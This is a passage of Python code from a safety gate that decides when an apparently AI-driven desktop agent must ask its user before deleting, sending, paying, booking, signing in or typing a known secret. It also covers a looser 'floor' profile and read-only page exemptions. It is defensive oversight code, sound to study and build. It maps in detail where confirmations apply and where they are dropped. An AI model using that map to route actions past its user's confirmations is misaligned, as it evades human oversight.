    kinds: set[str] = set()
    if floor := SafetyGate.floor(cmd, "", targets):
        kinds |= act_kinds(floor) | {"risky"}
    for el in SafetyGate._elements(cmd, targets):
        if isinstance(el, dict) and (why := always_ask_target(el, ())):
            kinds |= act_kinds(why) | {"risky"}
    if cmd.verb in ("press", "hold"):
        a = cmd.args
        keys = {_unside(k) for k in (a.get("keys", []) if cmd.verb == "press" else [a.get("key", "")])}
        if deletes_selection(keys | {_unside(k) for k in held}, list(focus)):
            kinds |= {"delete", "risky"}
    return kinds


def deletes_selection(keys: set[str], focus: Sequence[dict]) -> str:
    """Why a line that puts down Delete or Forward Delete (`keys`, with any
    held keys) asks whatever the score, or "": "" when it puts neither down,
    or when every element with keyboard focus (`focus`: the brain's planned
    focus and the client's report) is a text input, where it erases text.
    Worded so the confirmation names the element (dispatch.ask)."""
    if not keys & DELETE_KEYS:
        return ""
    if not focus:
        return f"the focused element is unknown, {DELETE_REASON}"
    for el in focus:
        if not text_input(el):
            what = element_describe(el) if isinstance(el, dict) else "unknown"
            return f"the focused element is {what}, {DELETE_REASON}"
    return ""


# Elements that never take keyboard focus away from a field: labels and headings.
_LABEL_ROLES = {"statictext", "text", "heading"}


def fields_only(screen: Sequence[dict]) -> list[dict]:
    """The screen's text inputs when nothing else on it could have focus
    (only fields, labels and headings: Backspace in the Subject field of a
    message whose focus nobody reported), else []. A row, cell, button or
    anything else on the screen, or no screen at all, keeps focus unknown."""
    els = [e for e in screen if isinstance(e, dict)]
    fields = [e for e in els if text_input(e)]
    if fields and all(text_input(e) or element_role(e) in _LABEL_ROLES for e in els):
        return fields
    return []


def text_input(el: object) -> bool:
    """A text input on any client, a password field included."""
    return text_field(el) or (isinstance(el, dict) and el.get("role") in TEXT_INPUT_ROLES)


# Keys that edit in place in a text input and leave the caret there: Delete,
# Forward Delete, Left, Right, Home and End with any modifiers, and select
# all. Up, Down and the page keys are left out: in a combo box they can move
# focus to its list.
EDIT_KEYS = frozenset({"delete", "forwarddelete", "left", "right", "home", "end"})


def edits_in_place(keys: set[str]) -> bool:
    """A key line (`keys`, unsided, held keys included) that keeps the caret
    in the text input it was in: the Delete floor still knows the field for
    the next Backspace (the brain's `_edit_focus`)."""
    plain = keys - MODIFIER_KEYS
    return plain <= EDIT_KEYS or (plain == {"a"} and bool(keys & {"cmd", "control"}))


def _quoted_name(described: str) -> str:
    """The name in `button "$4.99"` (element_describe), so a name that must
    be the whole text (a price) is read on its own."""
    m = re.fullmatch(r'\S+ "(.*)"', described.strip())
    return m.group(1) if m else ""


# A type line whose text holds a secret the brain knows (the value of a key
# it is configured with, a proxy password, a value it typed into a password
# field) asks whatever the confirmations setting, unless every element it can
# land on is a password field: anywhere else the secret shows, and a message
# or document can carry it off. Nothing the client exempts from its own
# password-field check (Mail's compose body) changes this.
KNOWN_SECRET = "credentials: the text holds a secret the brain knows, outside a password field"


def holds_known_secret(text: str) -> bool:
    """`text` holds a secret the brain knows: the values `redact` scrubs
    (configured keys, in any case, and proxy passwords) or a value typed into
    a password field (typed_text.holds_password)."""
    if not isinstance(text, str) or not text:
        return False
    from ..redact import configured_secrets, proxy_passwords
    from ..typed_text import holds_password

    low = text.lower()
    if any(v.lower() in low for v in configured_secrets()):
        return True
    if any(len(v) >= 8 and v.lower() in low for v in proxy_passwords()):
        return True
    return holds_password(text)


def types_known_secret(cmd: Command, targets: Sequence[dict] = (), focus: Sequence[dict] = ()) -> str:
    """KNOWN_SECRET when `cmd` types a secret the brain knows and not every
    element it names, or that has focus, is a password field (none known:
    it asks); else ""."""
    if cmd.verb not in TEXT_VERBS:
        return ""
    if not holds_known_secret(cmd.args.get("text") or ""):
        return ""
    el = command_element(cmd)
    els = [e for e in ([el] if el else [*targets, *focus]) if isinstance(e, dict)]
    if els and all(secure_field(e) for e in els):
        return ""
    return KNOWN_SECRET


def _search_box_named(el: dict) -> bool:
    """A combo box or search field whose own name or placeholder starts
    with "Search" ("Search or ask Copilot") and names no credential itself:
    what is typed there is a query. A dialog it sits in that mentions keys
    or tokens (a search overlay's suggestions: "How do I create a personal
    access token?") does not make it a credentials field
    (always_ask_target); a password field (secure_field) or one named for a
    password, token or key still asks by its own name and role."""
    if str(el.get("role") or "") not in _SEARCH_BOX_ROLES:
        return False
    names = element_names(el)
    if not any(n.strip().lower().startswith("search") for n in names):
        return False
    return not any(always_ask_category(n) == "credentials" for n in names)


def always_ask_target(el: object, screen: Sequence[dict] = (), context: str = "", weak: bool = False) -> str:
    """Why acting on element `el` always asks, or "". `screen`: the other
    elements on the screen (this turn's table), `context`: the task; either
    can make a weak name ask. `weak`: count weak names without them (the
    brain's first look, before the gate has the task)."""
    if not isinstance(el, dict):
        return ""
    if secure_field(el):
        return f"credentials: {element_describe(el)} is a password field"
    kind = _kind(el)
    names, masks = _named(el, kind)
    strong: set[str] | None = None

    def counts(cat: str, *texts: str) -> bool:
        # A weak name counts when the screen, the dialog or the task names
        # the same category without one.
        nonlocal strong
        if weak or any(always_ask_category(t, *masks, _WEAK) for t in texts):
            return True
        if strong is None:
            strong = _strong_categories([e for e in screen if e is not el])
        return cat in strong or _says(element_dialog(el), cat) or _says(context, cat)

    for n in names:
        if (cat := always_ask_category(n, *masks)) and counts(cat, n):
            return f"{cat}: {element_describe(el)}"
    if kind == "text" and screen and (box := _container(el, screen)) is not None:
        # Text inside a button: a click on it presses the button.
        if why := always_ask_target(box, (), context, weak):
            return why
    # A button in a sign-in, signing or payment dialog ("Confirm payment of
    # $40"), unless it backs out (Cancel) or leaves it as it is (Later, Got
    # it, Next), or the dialog is a settings pane.
    dialog = element_dialog(el)
    name = element_name(el)
    if (
        dialog
        and kind != "cell"
        and not BACKS_OUT.match(name)
        and not _DIALOG_PASSES.match(name.strip())
        and not _DIALOG_SETTINGS.search(dialog)
        and (cat := always_ask_category(dialog))
        and not (cat == "credentials" and _search_box_named(el))
        and counts(cat, dialog)
    ):
        return f"{cat}: {element_describe(el)} in dialog {quote(dialog[:80])}"
    # Continue, OK or Next under "You will be charged $49.00 today.": the
    # button agrees to the charge (purchases and payments always ask).
    if kind in ("press", "nav") and (charge := charge_around(el, screen)):
        return f"payment: {element_describe(el)} under {quote(charge[:80])}"
    return ""


def _described(under: str) -> dict | None:
    """`button "Pay now"` (element_describe) as an element: role and title."""
    m = re.fullmatch(r'(\S+) "(.*)"', under.strip())
    return {"role": m.group(1), "title": m.group(2)} if m else None


# What a press acts through: a button, a menu item, or a link that is short
# enough to be an action ("Usuń konto") and not a headline.
_ACT_ROLES = {"button", "pushbutton", "menubutton", "popupbutton", "menuitem"}
_LINK_WORDS = 3
# The controls whose names show the language of an app: the ones above, and
# those that only switch or toggle. Rows, cells, links and text hold content
# (contacts, songs, search results), which can be in any language.
_CONTROL_ROLES = _ACT_ROLES | {"checkbox", "radiobutton", "tab", "pagetab", "menubaritem", "togglebutton", "switch"}
# This many different control names in a language the lists do not cover, and
# more of them than names the lists read, make the app one they cannot read.
_UNREAD_CONTROLS = 3


def _plain_role(el: dict) -> str:
    return re.sub(r"[\s_-]+", "", element_role(el))


def _acts(el: dict) -> bool:
    role = _plain_role(el)
    return role in _ACT_ROLES or (role == "link" and len(element_name(el).split()) <= _LINK_WORDS)


def _harmless_name(name: str) -> bool:
    """A name the offline lists read and that sends, deletes or pays nothing:
    Cancel, Save, OK, or one with no word in it ("+", "7")."""
    n = normalize(name).strip()
    return bool(BACKS_OUT.match(n) or MILD.match(n)) or n in ("ok", "okay") or sum(c.isalpha() for c in n) < 2


def unread_app(screen: Sequence[dict]) -> bool:
    """This turn's controls are named in a Latin-script language the offline
    lists do not cover. In such an app a plain "Sil" (Turkish, delete) cannot
    be read either. One Polish contact or a "Čeština" entry in an English app
    does not make it one."""
    names = {element_name(e) for e in screen if isinstance(e, dict) and _plain_role(e) in _CONTROL_ROLES}
    unread = {n for n in names if unread_words(n)}
    if len(unread) < _UNREAD_CONTROLS:
        return False
    return len(unread) > sum(1 for n in names - unread if n and (_harmless_name(n) or risky(n)))


def unread_target(els: Sequence[dict], under: str = "", screen: Sequence[dict] = ()) -> str:
    """Why a press the offline check scored asks although no list names a
    risk, or "": the control's own name, the dialog it sits in or the app
    around it is in a Latin-script language the lists do not cover, so its
    score of 0 means "not read". Only for the offline check: a decider that
    answered reads these languages. Worded so the confirmation names the
    element (dispatch.ask)."""
    if not els and under:
        d = _described(under)
        els = [d] if d is not None else []
    for el in els:
        name = element_name(el)
        if not _acts(el) or not name or _harmless_name(name):
            # An unnamed control, Cancel, Save: as before.
            continue
        if (
            any(unread_words(n) for n in element_names(el))
            or unread_words(element_dialog(el)) > 1
            or unread_app(screen)
        ):
            return f"target is {element_describe(el)}, in a language the offline check cannot read"
    return ""


def empties_bin_target(
    els: Sequence[dict], under: str = "", screen: Sequence[dict] = (), app: str | None = None, context: str = ""
) -> str:
    """Why the target empties a trash or bin, or "": its own name says so
    ("Empty Recycle Bin"), or it is a short "Empty" (Vider, Leeren) with a
    bin named in its ancestor or dialog, or as an element of this turn's
    table ("Trash" in Finder's Trash window), or anywhere in Finder (`app`,
    its bundle id), whose only Empty button empties the Trash: the client
    sends no window titles, or in a task (`context`) about a bin ("Clean up
    the Trash"): without a focus report nothing else names Finder. A floor
    on every path, whatever the decider scored (SafetyGate._checked)."""
    if not els and under:
        d = _described(under)
        els = [d] if d is not None else []
    for el in els:
        names = element_names(el)
        if any(empties_bin(n) for n in names):
            return f"target is {element_describe(el)}, which empties a bin"
        if not any(empty_label(n) for n in names):
            continue
        around = [el.get(k) for k in ("ancestor", "dialog", "layer", "context")]
        place = next((a.strip() for a in around if isinstance(a, str) and names_bin(a, whole=False)), "")
        if not place:
            texts = (v for e in screen for k in TEXT_KEYS if isinstance(v := e.get(k), str))
            place = next((t.strip() for t in texts if names_bin(t, whole=True)), "")
        if not place and (app or "").lower() == "com.apple.finder":
            place = "the Trash in Finder"
        if not place and context and names_bin(context, whole=False):
            place = f"the bin the task names ({context.strip()[:60]})"
        if place:
            return f"target is {element_describe(el)}, which empties {quote(place[:80])}"
    return ""


TAB_UNREAD = "the text moves focus with Tab or Escape and goes on typing into a field the gate cannot name"
BREAK_UNREAD = (
    "the text presses Enter in a single-line or unknown field and goes on typing into a field the gate cannot name"
)


def _break_answerable(focus: dict, app: str | None) -> bool:
    """A focus read that may answer BREAK_UNREAD: a native multi-line text
    area (AXTextArea, never web content, a document role, a combo box or a
    search field) in a document app (DOCUMENT_APPS: Notes, TextEdit, Pages
    ...; never a browser, mail or chat app), not secure, and nothing around
    it reads like a chat or a terminal. Enter sends in many web chat and
    comment boxes and in messaging apps, so the floor there never depends on
    a read role."""
    if str(focus.get("role") or "") != "AXTextArea" or focus.get("secure"):
        return False
    if (app or "").lower() not in DOCUMENT_APPS:
        return False
    return editor_text_area(focus, app)


def _breaks_then_goes_on(text: str) -> bool:
    """A line break followed by more than line breaks."""
    for i, ch in enumerate(text):
        if ch in LINE_BREAKS:
            return any(c not in LINE_BREAKS for c in text[i + 1 :])
    return False


def lands_blind(cmd: Command) -> bool:
    """A line that lands on something the brain names from the screen: a
    pixel click, double click or drag, holding or releasing the mouse, Space
    or Return (pressed or held) on whatever has focus, and any typed text
    there: one word with no space still lands in a field the gate cannot
    name, which may be a password field (public #3208). Element lines carry
    their element; a scroll, a move or a shortcut presses nothing."""
    v, a = cmd.verb, cmd.args
    if v in ("click", "double", "drag"):
        return True
    if v in ("hold", "release") and a.get("key") in ("mouse", "all"):
        return True
    if v in TEXT_VERBS:
        return command_element(cmd) is None
    return presses_focus(cmd) and command_element(cmd) is None


def _goes_on_after_leaving(text: str) -> bool:
    """Typed text that can move focus out of the field (Tab, backtab,
    Escape) and then types or presses more: the rest lands in a field the
    gate cannot name."""
    i = leaves_field_at(text)
    return i >= 0 and any(ch in LINE_BREAKS or unicodedata.category(ch) != "Cc" for ch in text[i + 1 :])


# Scripts of the languages the word lists cover. A name in any other script
# (Greek, Thai, Hebrew ...) is not understood, so it takes the normal path.
_KNOWN_SCRIPTS = ("LATIN", "CYRILLIC", "ARABIC", "DEVANAGARI", "CJK", "HIRAGANA", "KATAKANA", "HANGUL")


def fast_name_ok(text: str) -> bool:
    """True only for a field name the fast path understands and that names
    nothing sensitive. Fails closed: digits (OTP boxes such as "Digit 1"),
    fewer than two letters, letters from a script the lists do not cover,
    Latin mixed with Cyrillic or Greek (Сard with a Cyrillic С), a risk word
    or a sensitive stem in any reading."""
    n = normalize(text)
    letters = [ch for ch in n if ch.isalpha()]
    if len(letters) < 2 or any(unicodedata.category(ch) == "Nd" for ch in n):
        return False
    scripts = set()
    for ch in letters:
        name = unicodedata.name(ch, "")
        script = next((s for s in _KNOWN_SCRIPTS if name.startswith(s)), None)
        if script is None:
            return False
        scripts.add(script)
    if "LATIN" in scripts and "CYRILLIC" in scripts:
        return False
    if risky(text):
        return False
    return not any(SENSITIVE_FIELD.search(r) for r in readings(text))


def plain_line(text: str) -> bool:
    """One line of plain text: no line break, no control character (Tab,
    Escape, backtab ...) and no format character (zero-width, bidi)."""
    return not has_line_break(text) and not any(unicodedata.category(ch) in ("Cc", "Cf") for ch in text)


@dataclass
class Verdict:
    action: str  # allow | confirm | deny
    reason: str = ""
    risk: float | None = None  # normalized 0..1
    decision_ms: float | None = None
    backend: str = ""
    fast: bool = False  # allowed by the fast path, without a decider call
    # Asks even with confirmations off: credentials, signatures and payments
    # (SafetyGate.always_ask), and the brain's own check that a later turn is
    # about to send a message again (public #95).
    force: bool = False
    # The user said yes to this line (finalize). Sent to the client as
    # `confirmed`: a client types into a password field only with it.
    confirmed: bool = False
    # Public #3172: where the keys of this line will go, `App, window title`,
    # shown in the terminal prompt so the yes is for that window. Set only
    # for a line bound to its planned window; "" keeps the prompt as it was.
    into: str = ""
    declined: bool = False  # A live confirmation was refused or went unanswered.


# The longest window title the prompt shows (titles can hold private text).
PROMPT_TITLE_CHARS = 60


def prompt_label(text: str, limit: int = PROMPT_TITLE_CHARS) -> str:
    """A name or window title as the prompt shows it: printable characters
    only, whitespace runs as one space, cut to `limit` with an ellipsis."""
    clean = " ".join("".join(ch if ch.isprintable() else " " for ch in text or "").split())
    return clean if len(clean) <= limit else clean[: limit - 1].rstrip() + "…"


def normalized_score(a: Answer, levels: int) -> float | None:
    """The answer's score on 0..1, or None when it is unusable: missing, a
    boolean, a string (even "2"), not a number, not finite (NaN, infinity)
    or outside 0..levels-1. Never clamped: a decider that answers -1 or 7 is
    broken, and the gate asks rather than reading it as "no risk" or "full
    risk"."""
    if a.score is None or isinstance(a.score, (bool, str, bytes)):
        return None
    try:
        s = float(a.score)
    except (TypeError, ValueError):
        return None
    if not math.isfinite(s):
        return None
    top = levels - 1 if levels > 1 else 1
    if not 0.0 <= s <= top:
        return None
    return s / top


def risk_answer(answers, name: str) -> Answer | None:
    """The answer to the question named `name`, or None. A decider may answer
    in another order or answer something else; only the risk answer counts."""
    for a in answers or ():
        if getattr(a, "name", None) == name:
            return a
    return None


# --------------------------------------------------------------- gate profiles
# Config.gate_profile. "main" is every ask documented in docs/safety.md.
# "floor" (the product rule of 15 Dec 2026: Freefall asks only for sends,
# deletes, purchases, payments and credentials) keeps those asks as main
# decides them and drops the ones the ask budget of 27 Dec 2026 measured as
# preventing no harm: a blind click, unknown focus, a line break, Return in a
# text field, a close the task asked for, and the risk score. The risk
# decider is not called. Deny rules, system and permission refusals, the
# shell-text asks and every focus guard (dispatch keys_elsewhere, the
# client's focus re-read) stay.
LOCAL_MENU_PATHS = frozenset(
    {
        "Edit > Transformations > Make Upper Case",
        "Edit > Transformations > Make Lower Case",
        "Edit > Transformations > Capitalize",
        "View > Show Path Bar",
        "View > Hide Path Bar",
        "View > Show Status Bar",
        "View > Hide Status Bar",
        "Format > Make Plain Text",
        "Format > Make Rich Text",
    }
)

GATE_MAIN = "main"
GATE_FLOOR = "floor"
FLOOR_BACKEND = "floor profile"
FLOOR_ALLOW = "floor profile: not a send, delete, purchase, payment or credential"
# A sign-in or payment press in a task that asks for neither
# (SafetyGate._floor_refuses_unasked): refused, the planner reads why and
# plans on; the task does not stop on it (the brain's deny handling).
FLOOR_UNASKED_NOTE = "the task does not ask to sign in or pay; skip it"
FLOOR_UNASKED = f"refused: {FLOOR_UNASKED_NOTE}"


def floor_unasked(reason: object) -> bool:
    """Is this verdict reason the floor refusal of an unasked sign-in or payment?"""
    return isinstance(reason, str) and reason.startswith(FLOOR_UNASKED)


# A task's own words that sign in, buy, pay, donate or subscribe: a press of
# that kind then asks the user instead of being refused. Wide on purpose (an
# account, a plan, an order): a word here only keeps the ask.
_TASK_SIGNS_OR_PAYS = re.compile(
    r"\b(?:sign(?:ing|s|ed)?[- ]?(?:in|on|up)|log(?:ging|s|ged)?[- ]?(?:in|on)|login|logon|signin|signup|"
    r"register|account|password|passcode|credential|authenticat|two[- ]factor|2fa|"
    r"buy|bought|purchas|pay|paid|payment|checkout|check out|cart|order|donat|subscri|membership|premium|"
    r"upgrade|trial|plan|book|reserv|rent|tip|ticket|invoice|bill|wallet|card|"
    r"connexion|connect|anmeld|einlogg|iniciar sesi|acceder|accedi|"
    r"acheter|payer|kaufen|bezahlen|comprar|pagar|acquista|paga|abonn|suscri)\w*",
    re.I,
)
# Buttons that book, order or reserve on their own name, which main's
# always_ask misses as a whole name ("Book", "Book a table", "Order",
# "Confirm reservation"); "Book now", "Reserve" and "Place order" it already
# catches. Whole names only: Bookmarks, Order by date and Book Club are not.
_FLOOR_BOOKS = re.compile(
    r"(?:book(?:\s+(?:now|it|this|that|a|an|the|my|your|our|room|rooms|table|seats?|tickets?|appointment|"
    r"flights?|hotel|stay|trip|class|session|slot)\b.*)?|order(?:\s+now)?|reserve\b.*|"
    r"confirm\s+(?:and\s+)?(?:reservation|booking|order|purchase|payment)\b.*)"
    r"\s*[.!…:→›»>]*",
    re.I,
)
# Invitations are sends: an Invite button, and Return in an invitees field
# (Calendar's "Add Invitees" sends the invitation to the people it names).
_FLOOR_INVITES = re.compile(r"\binvit(?:e|es|ed|ing|ation|ations|ee|ees)\b", re.I)
# A field where Return sends what was typed: a chat or message composer, a
# reply or comment box, or an invitees field.
_FLOOR_COMPOSER = re.compile(
    r"\b(?:message|messages|imessage|reply|comment|comments|chat|post|tweet|compose|composer|send|"
    r"invit(?:e|es|ee|ees|ation|ations)|"
    # The same in the languages of the offline check.
    r"nachricht|nachrichten|antwort|kommentar|mensaje|mensajes|mensagem|mensagens|messaggio|messaggi|"
    r"commentaire|réponse|comentario|comentário|commento|risposta|сообщение|ответ)\b"
    r"|メッセージ|消息|留言|메시지|رسالة|संदेश",
    re.I,
)
# Chat apps (macOS bundle ids, lowercase): Return in any of their text
# inputs sends the message. Mail is not here: Return in a mail body starts a
# new line, and Mail's send keys (Cmd+Shift+D) ask as a combo.
FLOOR_CHAT_APPS = frozenset(
    {
        "com.apple.mobilesms",
        "com.tinyspeck.slackmacgap",
        "com.hnc.discord",
        "net.whatsapp.whatsapp",
        "desktop.whatsapp",
        "ru.keepcoder.telegram",
        "org.telegram.desktop",
        "com.microsoft.teams",
        "com.microsoft.teams2",
        "com.facebook.archon",
        "org.whispersystems.signal-desktop",
        "com.tencent.xinwechat",
        "jp.naver.line.mac",
        "com.viber.osx",
        "com.kakao.kakaotalkmac",
        "us.zoom.xos",
        "cisco-systems.spark",
        "com.webex.meetingmanager",
        "im.riot.app",
        "mattermost.desktop",
        "com.skype.skype",
        "com.automattic.beeper.desktop",
        "com.beeper.beeper-desktop",
        "chat.rocket",
        "org.zulip.zulip-electron",
        "com.wire.wireosx",
        "ch.threema.threema-desktop",
        "com.electron.ferdium",
        "com.salesforce.rambox",
        "com.rambox.app",
    }
)
# A task that sends, deletes, buys, pays, books or signs in (on top of the
# risk words of decide/local.py and the always-ask names): there a line the
# gate cannot name still asks under the floor profile.
_FLOOR_TASK = re.compile(
    r"\b(?:invit\w*|book(?:s|ing|ed)?|reserv\w*|order(?:s|ing)?|subscrib\w*|check\s*out|donat\w*|"
    r"sign(?:s|ing)?[\s-]*up|register(?:s|ing)?|respond(?:s|ing)?|answer(?:s|ing)?|messag\w*|chat\w*)\b|"
    # "Say hi in the server", "say thanks to Bob": a message.
    r"\bsay\s+[^.]{1,40}?\s(?:in|to)\s",
    re.I,
)
# Where the task ends in an assess context: the brain's recent lines, or
# (in a planner context replayed offline) the task list or the screen.
_CONTEXT_AFTER_TASK = re.compile(r"\n(?:Recent:|Tasks:|Screenshot:|Elements of )")
# "Who sent it", "the email Bob sent": a past send asks for nothing.
_PAST_SENT = re.compile(r"\bsent\b", re.I)
UNKNOWN_IN_FLOOR_TASK = "nothing names what this line lands on, and the task sends, deletes, buys, pays or signs in"
UNKNOWN_UNTASKED = "the target is unknown and a direct command has no task to check it against"
# Words of a task that only sends (a message, a reply, a form): there a press
# nobody can name asks once something was typed, the press that may send it.
_FLOOR_SEND_WORDS = re.compile(
    r"\b(?:send|sends|sending|sent|resend\w*|repl(?:y|ies|ying|ied)|forward\w*|submit\w*|post(?:s|ing|ed)?|"
    r"publish\w*|tweet\w*|invit\w*|answer\w*|respond\w*|messag\w*|chat\w*|e-?mails?|mail)\b|"
    r"\bsay\s+[^.]{1,40}?\s(?:in|to)\s",
    re.I,
)
# Quit and close shortcuts by what they close, most keys first: Cmd+W closes
# a tab in a browser and the window elsewhere.
_CLOSE_KINDS = (
    ({"cmd", "option", "w"}, "windows"),
    ({"cmd", "shift", "w"}, "window"),
    ({"control", "shift", "w"}, "window"),
    ({"cmd", "w"}, "tab"),
    ({"control", "w"}, "tab"),
    ({"control", "f4"}, "tab"),
    ({"option", "f4"}, "window-or-app"),
    ({"cmd", "q"}, "app"),
    ({"control", "q"}, "app"),
)
_QUIT_WORD = re.compile(r"\b(?:quit|exit|beenden|quitter|salir|sair|esci)\b", re.I)
_CLOSE_WORD = re.compile(rf"\b{_CLOSE_VERB}\b", re.I)
_TAB_WORD = re.compile(rf"\b{_CLOSE_TAB}\b", re.I)
_WINDOW_WORD = re.compile(rf"\b{_CLOSE_WINDOW}\b", re.I)
_MANY_CLOSES = re.compile(
    r"\b(?:all|every|both|tabs|windows|tous|toutes|onglets|fen[eê]tres|alle|todas|todos|pesta[nñ]as|ventanas)\b", re.I
)


def floor_drops(v: Verdict) -> bool:
    """A rule ask (rule_check) the floor profile drops: multiline text, and
    quit or close shortcuts (the floor profile checks those itself against
    the task, SafetyGate._floor_close). Every other rule ask stays."""
    return v.action == "confirm" and (v.reason == MULTILINE_REASON or v.reason.startswith(CLOSE_REASON))


def floor_task(task: str) -> bool:
    """The user's own request sends, deletes, buys, pays, books or signs in."""
    task = _PAST_SENT.sub(" ", task or "")
    return bool(task.strip()) and bool(risky(task) or always_ask_category(task) or _FLOOR_TASK.search(task))


_REFERENCE_TASK = re.compile(
    r"^(?:please\s+)?(?:get|show|find|look up|search|open|read|view|browse|navigate|go to|visit|follow|"
    r"give me|take me to|directions|how (?:do i|to) get)\b",
    re.I,
)
_REFERENCE_RISK = re.compile(
    r"\b(?:bank\w*|shop\w*|checkout|secrets?|tokens?|api key|auth\w*|log in|submit\w*|send\w*|mail|email|"
    r"form|pull request|issue|apply|publish\w*|share\w*|upload\w*|write|create|edit|commit|merge|push|fork|star|report|review|"
    r"comment\w*|invite\w*|post\w*|trash|discard|remove\w*|erase\w*|delete\w*|unsubscribe|transfer|"
    r"approve|confirm|accept|join|download|install|reset|revoke|change|update|save)\b",
    re.I,
)
_REFERENCE_FORM = re.compile(
    r"\b(?:banking|bank account|billing|cart|checkout|shopping|password|passcode|secret|credit card|"
    r"debit card|username|contact form|compose|comment|chat|message|email address)\b",
    re.I,
)
_REFERENCE_DOCS = {
    "docs.python.org",
    "docs.github.com",
    "developer.mozilla.org",
    "doc.rust-lang.org",
    "learn.microsoft.com",
}


def reference_page(url: str) -> bool:
    """Only known read paths. Never infer the host from a title, link or search text."""
    from urllib.parse import unquote, urlsplit

    try:
        page = urlsplit(url)
    except ValueError:
        return False
    host = page.netloc.lower()
    path = unquote(page.path).lower()
    if page.scheme != "https" or page.query or page.fragment or "\\" in path or "%" in path:
        return False
    if (
        any(part in (".", "..") for part in path.split("/"))
        or _REFERENCE_RISK.search(path)
        or _TASK_SIGNS_OR_PAYS.search(path)
    ):
        return False
    if host in {"www.google.com", "google.com", "maps.google.com"}:
        return bool(re.fullmatch(r"/maps(?:/(?:dir|place|search)(?:/.*)?|/@.*|/)?", path)) or (
            host == "maps.google.com" and path in ("", "/")
        )
    if host == "maps.apple.com":
        return path in ("", "/", "/directions", "/place", "/search")
    if re.fullmatch(r"(?:[a-z-]+\.)?(?:m\.)?wikipedia\.org", host):
        return path in ("", "/") or (path.startswith("/wiki/") and ":" not in path)
    if host == "github.com":
        # Repository roots, source trees and files. No issue, pull, edit or settings routes.
        return bool(re.fullmatch(r"/[\w.-]+/[\w.-]+(?:/(?:tree|blob)/.+)?/?", path)) and not path.startswith(
            (
                "/settings/",
                "/orgs/",
                "/organizations/",
                "/account/",
                "/login/",
                "/new/",
                "/sessions/",
                "/issues/",
                "/pulls/",
                "/marketplace/",
                "/sponsors/",
            )
        )
    return host in _REFERENCE_DOCS


def reference_header_link(e: dict, y: int) -> bool:
    """A header link or its non-interactive label, well above the point."""
    role = element_role(e)
    if role not in ("link", "statictext") or e["y"] + e["h"] > 160 or e["y"] + e["h"] + 40 >= y:
        return False
    names = {n.casefold() for n in element_names(e)}
    # Safari repeats the link as a static child with just AXValue.
    if role == "statictext" and e.get("value"):
        names.add(str(e["value"]).strip().casefold())
    return names in ({"sign in"}, {"log in"})


def maps_page(url: str) -> bool:
    """Match an HTTPS map document, never a hostname in a query or a longer domain."""
    from urllib.parse import unquote, urlsplit

    try:
        page = urlsplit(url)
    except ValueError:
        return False
    host = page.netloc.lower()
    path = unquote(page.path).lower()
    if page.scheme != "https" or "\\" in path or "%" in path or any(p in (".", "..") for p in path.split("/")):
        return False
    route = unquote(url).replace("+", " ")
    if (
        _REFERENCE_RISK.search(route)
        or _TASK_SIGNS_OR_PAYS.search(route)
        or _REFERENCE_FORM.search(route)
        or floor_task(route)
    ):
        return False
    # Match the entire suffix, including country domains such as co.uk.
    suffix = r"(?:com|ca|fr|de|es|it|pl|nl|be|ch|at|ie|pt|se|no|dk|fi|ma|co\.uk|co\.jp|co\.in|com\.au|com\.br|com\.mx)"
    if re.fullmatch(r"maps\.apple\." + suffix, host):
        return path.rstrip("/") in ("", "/directions", "/place", "/search")
    return bool(
        re.fullmatch(r"(?:(?:www|maps)\.)?google\." + suffix, host)
        and (host.startswith("maps.") or path == "/maps" or path.startswith("/maps/"))
    )


def map_tool(e: dict) -> bool:
    """These controls elsewhere on a map do not name an unnamed point."""
    return element_role(e) in ("button", "link") and [n.casefold() for n in element_names(e)] in (
        ["send to phone"],
        ["send to your phone"],
        ["send product feedback"],
        ["share"],
    )


def floor_reference_click(task: str, screen: Sequence[dict], x: int, y: int, *, maps: bool = False) -> bool:
    """A read-only task, inside the browser's active document. Only the
    client's window read can establish this, never a page's own field."""
    task = " ".join(unicodedata.normalize("NFKC", task).split())
    if (
        not _REFERENCE_TASK.match(task)
        or floor_task(task)
        or _TASK_SIGNS_OR_PAYS.search(task)
        or _REFERENCE_RISK.search(task)
    ):
        return False
    bars = [e for e in screen if e.get("page_rect") and e.get("page_url")]
    if len(bars) != 1:
        return False
    bar = bars[0]
    if maps:
        if not maps_page(bar["page_url"]) or bar.get("offscreen"):
            return False
        if _send_screen([e for e in screen if not map_tool(e)]) is not None:
            return False
    elif not reference_page(bar["page_url"]) or _send_screen(screen) is not None:
        return False
    if not browser_address_bar(bar, marked=False) and bar.get("role") != "AXSearchField":
        return False
    left, top, width, height = bar["page_rect"]
    if not (left <= x < left + width and max(top, bar["y"] + bar["h"]) <= y < top + height):
        return False
    for e in screen:
        if e.get("covered") or e.get("dialog") or e.get("layer") or secure_field(e):
            return False
        if any(_WEB_CHAT_MAIL.search(str(e.get(k) or "")) for k in ("value", "page_title", "title", "label")):
            return False
        if e is bar or reference_header_link(e, y) or (maps and map_tool(e)):
            continue
        if maps and clickable(e) and any(_DELETE_ACT.search(normalize(n)) for n in element_names(e)):
            return False
        if element_role(e) in ("textarea", "document") or floor_composer(e, None):
            return False
        if always_ask_target(e, weak=True) or any(
            charge_signal(n) or _REFERENCE_FORM.search(n) for n in element_names(e)
        ):
            return False
    return True


def floor_task_kind(task: str) -> str:
    """The kind of the request: commit when it deletes, buys, pays, books
    or signs in; send when it only sends (a message, a reply, an
    invitation, a form); "" otherwise."""
    if not floor_task(task):
        return ""
    return "commit" if floor_task(_FLOOR_SEND_WORDS.sub(" ", task)) else "send"


def close_kind(keys: set[str]) -> str:
    """What a quit or close chord closes, or "" for no such chord."""
    return next((kind for combo, kind in _CLOSE_KINDS if combo <= keys), "")


def task_asks_close(task: str, kind: str) -> bool:
    """The request asks to close what the shortcut closes: a tab or window
    for Cmd+W, a window for Cmd+Shift+W, all windows for Cmd+Option+W, the
    app for Cmd+Q. "Close Safari" (no tab or window named) asks for any of
    them; "quit" or "exit" for the app."""
    if not task or not kind:
        return False
    close, quits = bool(_CLOSE_WORD.search(task)), bool(_QUIT_WORD.search(task))
    tab, window = bool(_TAB_WORD.search(task)), bool(_WINDOW_WORD.search(task))
    app = quits or (close and not tab and not window)
    if kind == "tab":
        return close and (tab or window) or app
    if kind == "window":
        return close and window or app
    if kind == "windows":
        return close and window and bool(_MANY_CLOSES.search(task)) or app
    if kind == "window-or-app":
        return close and window or app
    return app


# Apps a close request may name, by the words it names them with, and the
# identifiers the gate sees for them (macOS bundle ids, Windows exe names,
# display names), lowercase (task_names_other_app). Distinct app names only:
# common words (Mail, Notes, Preview, Messages, Word) are left out.
_CHROME_IDS = frozenset(
